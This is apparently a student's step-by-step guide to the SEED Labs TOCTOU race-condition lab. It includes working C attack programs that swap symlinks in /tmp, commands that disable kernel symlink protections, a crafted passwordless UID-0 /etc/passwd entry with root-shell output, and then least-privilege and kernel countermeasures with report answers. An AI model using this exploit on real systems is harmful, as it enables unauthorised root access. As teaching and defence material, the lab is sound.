# SEED Labs: Race Condition Vulnerability Lab Guide

**Course Reference:** Software Security / Computer & Internet Security (SEED Labs)
**Lab Document:** [SW_Race_Condition.pdf](file:///c:/Users/HabiburRahmanShalin/workstation/shaleen/iit/cyber_security/class-contents/lab-contents/SW_Race_Condition.pdf)
**Lab Source Files:** [race-condition-lab](file:///c:/Users/HabiburRahmanShalin/workstation/shaleen/iit/cyber_security/class-contents/lab-contents/race-condition-lab)
**Target Environment:** SEED Ubuntu 20.04 VM
**Working Directory (VM):** `/home/seed/Downloads/Labsetup_Race/`

---

## Table of Contents

1. [📋 Quick Copy Command Cheatsheet (Ubuntu 20.04)](#-quick-copy-command-cheatsheet-ubuntu-2004)
2. [Lab Overview &amp; Core Security Principles](#1-lab-overview--core-security-principles)
3. [Environment Setup &amp; Disabling Protections](#2-environment-setup--disabling-protections)
4. [The Vulnerable Program (`vulp.c`)](#3-the-vulnerable-program-vulpc)
5. [Task 1: Target Selection (`/etc/passwd`)](#4-task-1-target-selection-etcpasswd)
6. [Task 2: Launching the Race Condition Attack](#5-task-2-launching-the-race-condition-attack)
   - [Task 2.A: Simulating a Slow Machine](#task-2a-simulating-a-slow-machine)
   - [Task 2.B: The Real Attack (Non-Atomic Unlink/Symlink)](#task-2b-the-real-attack-non-atomic-unlinksymlink)
   - [Task 2.C: Improved Attack Method (Atomic Swap with `renameat2`)](#task-2c-improved-attack-method-atomic-swap-with-renameat2)
7. [Task 3: Countermeasures &amp; Defense Evaluation](#6-task-3-countermeasures--defense-evaluation)
   - [Task 3.A: Applying the Principle of Least Privilege](#task-3a-applying-the-principle-of-least-privilege)
   - [Task 3.B: Using Ubuntu 20.04 Built-in Protection Scheme](#task-3b-using-ubuntu-2004-built-in-protection-scheme)
8. [Summary of Files to Change &amp; Expected Verification Outputs](#7-summary-of-files-to-change--expected-verification-outputs)
9. [Lab Questions &amp; Official Answers for Report](#8-lab-questions--official-answers-for-report)

---

## 📋 Quick Copy Command Cheatsheet (Ubuntu 20.04)

> [!TIP]
> Click the **Copy** button on the top-right of any command block.
> **Default credentials:** User `seed`, password `dees`.
> **Terminal setup:** Open two terminal windows side-by-side in `/home/seed/Downloads/Labsetup_Race/`.

---

### ▶ Task 0: File Sync, Permissions & Initial Setup

> **What is being done:** The official SEED zip only includes `vulp.c` and `target_process.sh`. We copy the full attack C programs and fixed versions from the shared folder into the VM workspace, compile all Set-UID binaries, back up the critical system password file, and disable kernel symlink protections.

#### Step 1: Copy sources to lab directory

```bash
cp /home/seed/cyber_security/class-contents/lab-contents/race-condition-lab/* /home/seed/Downloads/Labsetup_Race/
```

#### Step 2: Navigate to lab directory

```bash
cd /home/seed/Downloads/Labsetup_Race
```

#### Step 3: Verify copied files

```bash
ls -1 /home/seed/Downloads/Labsetup_Race/
```

```text
attack_atomic.c
attack_basic.c
attack_input
automate_race_condition_lab.sh
Makefile
target_process.sh
target_run.sh
vulp.c
vulp_fixed.c
vulp_sleep.c
```

#### Step 4: Compile all binaries and set root Set-UID permissions

```bash
gcc vulp.c -o vulp && sudo chown root vulp && sudo chmod 4755 vulp
gcc vulp_sleep.c -o vulp_sleep && sudo chown root vulp_sleep && sudo chmod 4755 vulp_sleep
gcc vulp_fixed.c -o vulp_fixed && sudo chown root vulp_fixed && sudo chmod 4755 vulp_fixed
gcc attack_basic.c -o attack_basic
gcc attack_atomic.c -o attack_atomic
chmod +x target_run.sh
```

#### Step 5: Verify permissions (look for `s` in `-rwsr-xr-x`)

```bash
ls -l vulp vulp_sleep vulp_fixed attack_basic attack_atomic target_run.sh
```

```text
-rwxr-xr-x 1 seed seed ... attack_atomic
-rwxr-xr-x 1 seed seed ... attack_basic
-rwxr-xr-x 1 seed seed ... target_run.sh
-rwsr-xr-x 1 root seed ... vulp
-rwsr-xr-x 1 root seed ... vulp_fixed
-rwsr-xr-x 1 root seed ... vulp_sleep
```

#### Step 6: Create safety backup of `/etc/passwd`

```bash
sudo cp /etc/passwd /etc/passwd.bak
ls -l /etc/passwd.bak
```

```text
-rw-r--r-- 1 root root ... /etc/passwd.bak
```

#### Step 7: Turn off Ubuntu 20.04 kernel protections

```bash
sudo sysctl -w fs.protected_symlinks=0
sudo sysctl -w fs.protected_regular=0
```

```text
fs.protected_symlinks = 0
fs.protected_regular = 0
```

#### Step 8: Verify protections are disabled

```bash
sudo sysctl fs.protected_symlinks fs.protected_regular
```

```text
fs.protected_symlinks = 0
fs.protected_regular = 0
```

---

### ▶ Task 1: Choosing Our Target (`/etc/passwd`)

> **What is being done:** Verifying that appending a specially formatted entry with UID `0` and the magic hash `U6aMy0wojraho` into `/etc/passwd` grants instantaneous root access without needing a password. After verification, the entry is deleted to leave the system clean for the exploit tasks.

#### Step 1: Manually append the test root account

```bash
sudo bash -c 'echo "test:U6aMy0wojraho:0:0:test:/root:/bin/bash" >> /etc/passwd'
```

#### Step 2: Verify the line was appended

```bash
tail -n 1 /etc/passwd
```

```text
test:U6aMy0wojraho:0:0:test:/root:/bin/bash
```

#### Step 3: Switch user to `test` (press **Enter** when prompted for password)

```bash
su test
```

```text
Password: 
root@VM:/home/seed/Downloads/Labsetup_Race#
```

#### Step 4: Verify root identity

```bash
id
```

```text
uid=0(root) gid=0(root) groups=0(root)
```

#### Step 5: Check username

```bash
whoami
```

```text
root
```

#### Step 6: Exit the root shell back to user `seed`

```bash
exit
```

```text
exit
seed@VM:~/Downloads/Labsetup_Race$
```

#### Step 7: Restore clean `/etc/passwd`

```bash
sudo cp /etc/passwd.bak /etc/passwd
```

#### Step 8: Confirm `test` account is removed

```bash
grep test /etc/passwd && echo "DIRTY" || echo "CLEAN"
```

```text
CLEAN
```

---

### ▶ Task 2.A: Simulating a Slow Machine (10-Second Window)

> **What is being done:** The program `vulp_sleep.c` has an artificial `sleep(10)` placed between `access()` and `fopen()`. This creates a 10-second human window. We pass the check on a safe file (`/dev/null`), then switch the symlink to `/etc/passwd` during the pause, causing `vulp_sleep` to write our root account into `/etc/passwd`.

* **Files modified:** `vulp.c` modified to add `sleep(10)` between `access()` and `fopen()` (saved as `vulp_sleep.c`).
* **Terminals needed:** 2 terminals in `/home/seed/Downloads/Labsetup_Race/`.

#### Step 1 (Terminal 1): Create initial harmless symlink

```bash
cd /home/seed/Downloads/Labsetup_Race && ln -sf /dev/null /tmp/XYZ
```

#### Step 2 (Terminal 1): Verify symlink points to `/dev/null`

```bash
ls -ld /tmp/XYZ
```

```text
lrwxrwxrwx 1 seed seed 9 ... /tmp/XYZ -> /dev/null
```

#### Step 3 (Terminal 1): Start `vulp_sleep` and input payload

```bash
./vulp_sleep
```

*(When it pauses waiting for input, paste the payload and press **Enter**):*

```text
test:U6aMy0wojraho:0:0:test:/root:/bin/bash
```

*(The check passes on `/dev/null`. The program now sleeps for 10 seconds).*

#### Step 4 (Terminal 2 — within 10 seconds): Switch symlink to `/etc/passwd`

```bash
cd /home/seed/Downloads/Labsetup_Race && ln -sf /etc/passwd /tmp/XYZ
```

#### Step 5 (Terminal 2): Verify symlink was redirected

```bash
ls -ld /tmp/XYZ
```

```text
lrwxrwxrwx 1 seed seed 11 ... /tmp/XYZ -> /etc/passwd
```

#### Step 6 (Terminal 1): After program exits, verify `/etc/passwd` was modified

```bash
tail -n 2 /etc/passwd
```

```text
test:U6aMy0wojraho:0:0:test:/root:/bin/bash
```

#### Step 7 (Terminal 1): Clean up before Task 2.B

```bash
sudo cp /etc/passwd.bak /etc/passwd && rm -f /tmp/XYZ
```

#### Step 8 (Terminal 1): Confirm clean state

```bash
grep test /etc/passwd && echo "DIRTY" || echo "CLEAN"
```

```text
CLEAN
```

---

### ▶ Task 2.B: The Real Attack (Non-Atomic Unlink/Symlink)

> **What is being done:** Testing a real race condition attack where `vulp` has NO `sleep()`. The attacker program (`attack_basic.c`) repeatedly deletes and recreates symlinks using `unlink()` and `symlink()` in a loop. Simultaneously, `target_run.sh` feeds the payload to `vulp`. We observe why this basic method deadlocks due to the sticky-bit in `/tmp`.

* **Files used/created:** `attack_basic.c` (C program with `unlink` + `symlink`), `target_run.sh` (victim automation script).
* **Terminals needed:** 2 terminals.

#### Step 1: Ensure clean state

```bash
cd /home/seed/Downloads/Labsetup_Race
sudo cp /etc/passwd.bak /etc/passwd
rm -f /tmp/XYZ
```

#### Step 2 (Terminal 1): Start basic attacker

```bash
cd /home/seed/Downloads/Labsetup_Race && ./attack_basic
```

*(Runs silently in a loop — no console output. Leave it running).*

#### Step 3 (Terminal 2): Start victim loop

```bash
cd /home/seed/Downloads/Labsetup_Race && ./target_run.sh
```

#### Step 4 (Terminal 2): Observe output (deadlock on sticky bit)

```text
No permission 
No permission 
No permission 
No permission 
...
```

#### Step 5 (Terminal 2): Check `/tmp/XYZ` ownership to diagnose the stall

```bash
ls -l /tmp/XYZ
```

```text
-rw-r--r-- 1 root root ... /tmp/XYZ
```

> **Diagnostic Finding:** `/tmp/XYZ` has become a regular file owned by `root`. The attack program was context-switched out between its own `unlink()` and `symlink()`, so `vulp` ran `fopen("a+")` on a missing name and created the file as `root`. Because `/tmp` has the sticky bit (`+t`), unprivileged user `seed` can no longer `unlink()` it, so `./target_run.sh` is stuck printing `No permission`.

#### Step 6 (Terminal 2): Recover with root's help and resume (the "cheat")

`Ctrl+C` the stuck loop in Terminal 2, delete the root-owned file, then rerun. The basic attack **does** eventually succeed this way — it just needs root to clear the stall each time it happens.

```bash
sudo rm -f /tmp/XYZ
./target_run.sh
```

*(Repeat Step 5 + this step whenever it stalls. Within a few rounds you will see:)*

```text
STOP... The passwd file has been changed
```

> **Key lesson:** 2.B works only because `root` keeps deleting the stuck file for us. Needing root's help is not a real attack — this is exactly what Task 2.C removes by making the swap atomic.

#### Step 7 (Terminal 1): Stop attacker and clean up

Press `Ctrl+C` in Terminal 1, then run:

```bash
sudo rm -f /tmp/XYZ && sudo cp /etc/passwd.bak /etc/passwd
```

---

### ▶ Task 2.C: Improved Attack Method (Atomic Swap with `renameat2`)

> **What is being done:** Solving the Task 2.B deadlock by replacing non-atomic `unlink()`/`symlink()` with the atomic Linux system call `renameat2()` using the `RENAME_EXCHANGE` flag. The symlink `/tmp/XYZ` is never deleted, preventing `vulp` from ever creating a root-owned regular file. This achieves reliable, fully automated privilege escalation.

* **Files used/created:** `attack_atomic.c` (uses `renameat2` to swap `/tmp/XYZ` and `/tmp/ABC`).
* **Terminals needed:** 2 terminals.

#### Step 1: Initialize clean environment and verify symlink protections are off

```bash
cd /home/seed/Downloads/Labsetup_Race
rm -f /tmp/XYZ /tmp/ABC
sudo cp /etc/passwd.bak /etc/passwd
sudo sysctl -w fs.protected_symlinks=0
sudo sysctl -w fs.protected_regular=0
```

```text
fs.protected_symlinks = 0
fs.protected_regular = 0
```

#### Step 2 (Terminal 1): Start atomic attacker

```bash
cd /home/seed/Downloads/Labsetup_Race && ./attack_atomic
```

*(Runs silently in background swapping symlinks — leave running).*

#### Step 3 (Terminal 2): Start victim execution loop

```bash
cd /home/seed/Downloads/Labsetup_Race && ./target_run.sh
```

#### Step 4 (Terminal 2): Watch for successful race condition exploit

```text
No permission 
No permission 
No permission 
STOP... The passwd file has been changed
```

#### Step 5 (Terminal 1): Stop the attacker immediately

Press `Ctrl+C` in Terminal 1.

#### Step 6 (Terminal 2): Verify that `/etc/passwd` was modified

```bash
tail -n 2 /etc/passwd
```

```text
test:U6aMy0wojraho:0:0:test:/root:/bin/bash
```

#### Step 7 (Terminal 2): Verify root login using the newly injected account

```bash
su test
```

*(Press **Enter** at password prompt)*

```text
Password: 
root@VM:/home/seed/Downloads/Labsetup_Race#
```

#### Step 8 (Terminal 2): Confirm root privileges

```bash
id
```

```text
uid=0(root) gid=0(root) groups=0(root)
```

```bash
whoami
```

```text
root
```

#### Step 9: Exit root shell and restore `/etc/passwd`

```bash
exit
sudo cp /etc/passwd.bak /etc/passwd
rm -f /tmp/XYZ /tmp/ABC
```

#### Step 10: Confirm system is restored

```bash
grep test /etc/passwd && echo "DIRTY" || echo "CLEAN"
```

```text
CLEAN
```

---

### ▶ Task 3.A: Applying the Principle of Least Privilege (`seteuid`)

> **What is being done:** Implementing code-level defense. In `vulp_fixed.c`, we drop effective root privileges to the Real UID (`seed`) using `seteuid(getuid())` before opening the file with `fopen()`. Even if the symlink points to `/etc/passwd`, `fopen()` runs as `seed` and the operating system rejects write access.

* **Files modified:** `vulp.c` modified to drop root privileges with `seteuid(real_uid)` before `fopen()` (saved as `vulp_fixed.c`).
* **Terminals needed:** 2 terminals.

#### Step 1: Clean state

```bash
cd /home/seed/Downloads/Labsetup_Race
rm -f /tmp/XYZ /tmp/ABC
sudo cp /etc/passwd.bak /etc/passwd
```

#### Step 2: Verify `vulp_fixed` binary has Set-UID permissions

```bash
ls -l vulp_fixed
```

```text
-rwsr-xr-x 1 root seed ... vulp_fixed
```

#### Step 3 (Terminal 1): Start atomic attacker

```bash
cd /home/seed/Downloads/Labsetup_Race && ./attack_atomic
```

#### Step 4 (Terminal 2): Run 200 iterations of fixed program

```bash
cd /home/seed/Downloads/Labsetup_Race && for i in {1..200}; do echo "test:U6aMy0wojraho:0:0:test:/root:/bin/bash" | ./vulp_fixed; done
```

```text
No permission 
No permission 
No permission 
...
```

#### Step 5 (Terminal 1): Stop attacker

Press `Ctrl+C` in Terminal 1.

#### Step 6 (Terminal 2): Verify `/etc/passwd` was NOT modified (Defense Success)

```bash
tail -n 2 /etc/passwd
```

```text
seed:x:1000:1000:SEED,,,:/home/seed:/bin/bash
```

```bash
grep test /etc/passwd && echo "VULNERABLE" || echo "DEFENDED"
```

```text
DEFENDED
```

#### Step 7: Clean temporary symlinks

```bash
rm -f /tmp/XYZ /tmp/ABC
```

---

### ▶ Task 3.B: Using Ubuntu 20.04 Built-in Protection Scheme

> **What is being done:** Evaluating OS kernel-level protection. We re-enable `fs.protected_symlinks=1` and `fs.protected_regular=1`. We then run the original vulnerable `vulp` against the atomic attack. The Linux kernel detects that the symlink in sticky `/tmp` is owned by `seed` while the process is running with EUID `0` (`root`), and refuses to follow it.

* **Files used:** Original vulnerable `vulp`, `attack_atomic.c`, `target_run.sh`.
* **Terminals needed:** 2 terminals.

#### Step 1: Turn kernel protections back ON

```bash
sudo sysctl -w fs.protected_symlinks=1
sudo sysctl -w fs.protected_regular=1
```

```text
fs.protected_symlinks = 1
fs.protected_regular = 1
```

#### Step 2: Verify protections are active

```bash
sudo sysctl fs.protected_symlinks fs.protected_regular
```

```text
fs.protected_symlinks = 1
fs.protected_regular = 1
```

#### Step 3: Clean state

```bash
cd /home/seed/Downloads/Labsetup_Race
rm -f /tmp/XYZ /tmp/ABC
sudo cp /etc/passwd.bak /etc/passwd
```

#### Step 4 (Terminal 1): Start atomic attacker

```bash
cd /home/seed/Downloads/Labsetup_Race && ./attack_atomic
```

#### Step 5 (Terminal 2): Run victim loop against vulnerable `vulp`

```bash
cd /home/seed/Downloads/Labsetup_Race && ./target_run.sh
```

```text
No permission 
No permission 
No permission 
No permission 
...
```

*(The loop runs indefinitely — the kernel blocks symlink dereference).*

#### Step 6: Stop both processes

Press `Ctrl+C` in Terminal 1 and Terminal 2.

#### Step 7: Verify `/etc/passwd` was NOT modified (Kernel Defense Success)

```bash
grep test /etc/passwd && echo "VULNERABLE" || echo "DEFENDED"
```

```text
DEFENDED
```

#### Step 8: Full final clean up

```bash
killall attack_atomic 2>/dev/null
sudo cp /etc/passwd.bak /etc/passwd
rm -f /tmp/XYZ /tmp/ABC
```

---

## 1. Lab Overview & Core Security Principles

### The Vulnerability: TOCTOU

A **Time-of-Check to Time-of-Use (TOCTOU)** race condition happens when a privileged program checks the validity of a resource (e.g., using `access()`) and then operates on that resource (e.g., using `fopen()`) in separate, non-atomic steps.

```
Privileged Process (vulp - EUID 0):
       [ access("/tmp/XYZ", W_OK) ] ─── TIME GAP (microseconds) ───> [ fopen("/tmp/XYZ", "a+") ]
                   │                                                              │
             Evaluates RUID                                                 Evaluates EUID
             (seed has rights)                                              (root has rights)
                   │                                                              │
Attacker Process (attack_atomic):                                                 │
                   └──> [ Atomically swaps /tmp/XYZ to point to /etc/passwd ] ────┘
```

Because `access()` checks the **Real UID** (`seed`), the check passes. But when `fopen()` executes, it runs with the **Effective UID** (`root`), writing the input into `/etc/passwd`.

---

## 2. Environment Setup & Disabling Protections

Ubuntu 20.04 includes two sysctl flags that protect `/tmp`:

1. `fs.protected_symlinks = 1`: Disallows following symlinks in sticky world-writable directories unless the follower owns the symlink or the directory owner owns it.
2. `fs.protected_regular = 1`: Disallows opening regular files in sticky directories that the opener does not own.

Both are disabled for Tasks 2.A, 2.B, 2.C, and 3.A, and re-enabled for Task 3.B.

---

## 3. The Vulnerable Program (`vulp.c`)

### Source Code (`vulp.c`)

```c
/* vulp.c */
#include <stdio.h>
#include <unistd.h>
#include <string.h>

int main()
{
    char * fn = "/tmp/XYZ";
    char buffer[60];
    FILE *fp;

    /* Get user input */
    scanf("%50s", buffer);

    if (!access(fn, W_OK)) {           /* Check: evaluated with Real UID */
        fp = fopen(fn, "a+");          /* Use:   evaluated with Effective UID */
        fwrite("\n", sizeof(char), 1, fp);
        fwrite(buffer, sizeof(char), strlen(buffer), fp);
        fclose(fp);
    }
    else {
        printf("No permission \n");
    }

    return 0;
}
```

---

## 4. Task 1: Target Selection (`/etc/passwd`)

### Account Record Format

```text
username:password_hash:UID:GID:GECOS:home_directory:shell
```

### Crafted Payload

```text
test:U6aMy0wojraho:0:0:test:/root:/bin/bash
```

* `test`: Account name.
* `U6aMy0wojraho`: Password hash representing an empty password.
* `0`: User ID (UID 0 grants root privileges regardless of username).
* `0`: Group ID (root group).
* `/root`: Root home directory.
* `/bin/bash`: Default shell.

---

## 5. Task 2: Launching the Race Condition Attack

---

### Task 2.A: Simulating a Slow Machine

#### File Created/Changed: `vulp_sleep.c`

Difference from `vulp.c`: Added `sleep(10)` between `access()` and `fopen()`.

```c
/* vulp_sleep.c snippet */
    if (!access(fn, W_OK)) {
        /* ARTIFICIAL 10-SECOND WINDOW */
        sleep(10);

        fp = fopen(fn, "a+");
        fwrite("\n", sizeof(char), 1, fp);
        fwrite(buffer, sizeof(char), strlen(buffer), fp);
        fclose(fp);
    }
```

---

### Task 2.B: The Real Attack (Non-Atomic Unlink/Symlink)

#### File Created: `attack_basic.c`

```c
/* attack_basic.c */
#include <stdio.h>
#include <unistd.h>

int main()
{
    while (1) {
        unlink("/tmp/XYZ");
        symlink("/dev/null", "/tmp/XYZ");
        usleep(100);

        unlink("/tmp/XYZ");
        symlink("/etc/passwd", "/tmp/XYZ");
        usleep(100);
    }
    return 0;
}
```

#### File Created/Changed: `target_run.sh`

In the SEED default `target_process.sh`, the payload was `hello` or generic input. In `target_run.sh`, we pipe the actual root payload into `./vulp`:

```bash
#!/bin/bash
# target_run.sh

PAYLOAD="test:U6aMy0wojraho:0:0:test:/root:/bin/bash"
CHECK_FILE="ls -l /etc/passwd"
old=$($CHECK_FILE)
new=$($CHECK_FILE)

while [ "$old" == "$new" ]
do
    echo "$PAYLOAD" | ./vulp
    new=$($CHECK_FILE)
done

echo "STOP... The passwd file has been changed"
```

---

### Task 2.C: Improved Attack Method (Atomic Swap with `renameat2`)

#### File Created: `attack_atomic.c`

Uses `renameat2` with `RENAME_EXCHANGE` flag to atomically swap `/tmp/XYZ` and `/tmp/ABC`:

```c
/* attack_atomic.c */
#define _GNU_SOURCE
#include <stdio.h>
#include <unistd.h>
#include <fcntl.h>
#include <linux/fs.h>

int main()
{
    unsigned int flags = RENAME_EXCHANGE;

    unlink("/tmp/XYZ");
    symlink("/dev/null", "/tmp/XYZ");

    unlink("/tmp/ABC");
    symlink("/etc/passwd", "/tmp/ABC");

    while (1) {
        renameat2(0, "/tmp/XYZ", 0, "/tmp/ABC", flags);
        usleep(50);
    }

    return 0;
}
```

---

## 6. Task 3: Countermeasures & Defense Evaluation

---

### Task 3.A: Applying the Principle of Least Privilege

#### File Created/Changed: `vulp_fixed.c`

Calls `seteuid(getuid())` before opening the file. This drops EUID from `0` to `1000` (`seed`):

```c
/* vulp_fixed.c */
#include <stdio.h>
#include <unistd.h>
#include <string.h>

int main()
{
    char * fn = "/tmp/XYZ";
    char buffer[60];
    FILE *fp;

    uid_t real_uid = getuid();

    scanf("%50s", buffer);

    /* Principle of Least Privilege: Drop root privilege to Real UID */
    seteuid(real_uid);

    fp = fopen(fn, "a+");
    if (fp != NULL) {
        fwrite("\n", sizeof(char), 1, fp);
        fwrite(buffer, sizeof(char), strlen(buffer), fp);
        fclose(fp);
    } else {
        printf("No permission \n");
    }

    return 0;
}
```

---

### Task 3.B: Using Ubuntu 20.04 Built-in Protection Scheme

#### Protection Mechanics

* Under `fs.protected_symlinks = 1`, symlinks in sticky world-writable directories (like `/tmp`) can only be traversed if:
  1. The process following the symlink owns the symlink, **OR**
  2. The owner of the sticky directory owns the symlink.
* Here:
  - Process following symlink: `root` (EUID 0)
  - Symlink owner: `seed` (UID 1000)
  - Directory owner: `root` (UID 0)
* Condition 1 fails (`root` != `seed`). Condition 2 fails (symlink owner `seed` != directory owner `root`). The kernel denies traversal with `EACCES`.

---

## 7. Summary of Files to Change & Expected Verification Outputs

| Lab Task           | File to Create/Change                 | Change Description                                       | Compilation Command                                              | Key Output to Verify                                               |
| :----------------- | :------------------------------------ | :------------------------------------------------------- | :--------------------------------------------------------------- | :----------------------------------------------------------------- |
| **Setup**    | `/etc/passwd`                       | Backup to `/etc/passwd.bak`                            | N/A                                                              | `fs.protected_symlinks = 0`                                      |
| **Task 1**   | `/etc/passwd`                       | Append `test:U6aMy0wojraho:0:0:...`                    | N/A                                                              | `id` -> `uid=0(root)`                                          |
| **Task 2.A** | `vulp_sleep.c`                      | Add `sleep(10)` between check and use                  | `gcc vulp_sleep.c -o vulp_sleep && sudo chmod 4755 vulp_sleep` | `tail -n 2 /etc/passwd` shows `test` account                   |
| **Task 2.B** | `attack_basic.c`, `target_run.sh` | Non-atomic `unlink`/`symlink` loop; payload pipeline | `gcc attack_basic.c -o attack_basic`                           | `ls -l /tmp/XYZ` shows `-rw-r--r-- root root` (deadlock)       |
| **Task 2.C** | `attack_atomic.c`                   | Atomic swap via `renameat2(RENAME_EXCHANGE)`           | `gcc attack_atomic.c -o attack_atomic`                         | `STOP... The passwd file has been changed`                       |
| **Task 3.A** | `vulp_fixed.c`                      | Drop root privilege with `seteuid(getuid())`           | `gcc vulp_fixed.c -o vulp_fixed && sudo chmod 4755 vulp_fixed` | 200 iterations complete; `grep test /etc/passwd` -> `DEFENDED` |
| **Task 3.B** | Kernel sysctl                         | Re-enable `fs.protected_symlinks=1`                    | N/A                                                              | `target_run.sh` runs indefinitely; `DEFENDED`                  |

---

## 8. Lab Questions & Official Answers for Report

### Task 2.B Analysis: Why did the basic attack fail / deadlock?

> `/tmp` in Ubuntu has the sticky bit (`chmod +t`) enabled. The attack program itself has a race condition: `unlink()` and `symlink()` are two separate calls, so if a context switch lands between them, `vulp` runs `fopen("/tmp/XYZ", "a+")` on a name that currently exists as nothing, and creates a new regular file owned by `root`. Once owned by `root`, unprivileged `seed` cannot `unlink()` it, so the loop stalls with `No permission`. The attack can still succeed by having `root` manually delete the stuck file (`sudo rm /tmp/XYZ`) and rerunning — but relying on root's help is not a real attack, which is why Task 2.C replaces the non-atomic swap with `renameat2()`.

### Task 2.C Analysis: How does `renameat2` solve the problem?

> `renameat2(0, "/tmp/XYZ", 0, "/tmp/ABC", RENAME_EXCHANGE)` performs an atomic swap of two directory entries in a single kernel system call. At no point in time does `/tmp/XYZ` cease to exist. Therefore, `vulp`'s `fopen()` can never create a new regular file owned by `root`, completely eliminating the sticky-bit deadlock.

### Task 3.A Analysis: Why does `seteuid(real_uid)` eliminate the vulnerability?

> In Set-UID programs, `access()` checks the Real UID (`seed`), but `fopen()` opens with the Effective UID (`root`). By executing `seteuid(real_uid)` before `fopen()`, the Effective UID is downgraded to match `seed`. Even if the symlink is swapped to point to `/etc/passwd`, the operating system enforces file permissions against UID `1000`, rejecting write access with `Permission denied`.

### Task 3.B Analysis: How does the kernel protection work and what are its limitations?

> **Mechanism:** The Linux kernel prevents symlink following in sticky directories (`/tmp`) if the follower UID differs from the symlink owner UID and directory owner UID.
> **Limitations:**
>
> 1. It only protects directories with the sticky bit (`+t`). Non-sticky world-writable directories remain completely vulnerable.
> 2. It does not defend against hard link attacks or code-level TOCTOU flaws that race to create new files (`O_CREAT | O_EXCL` is still required).
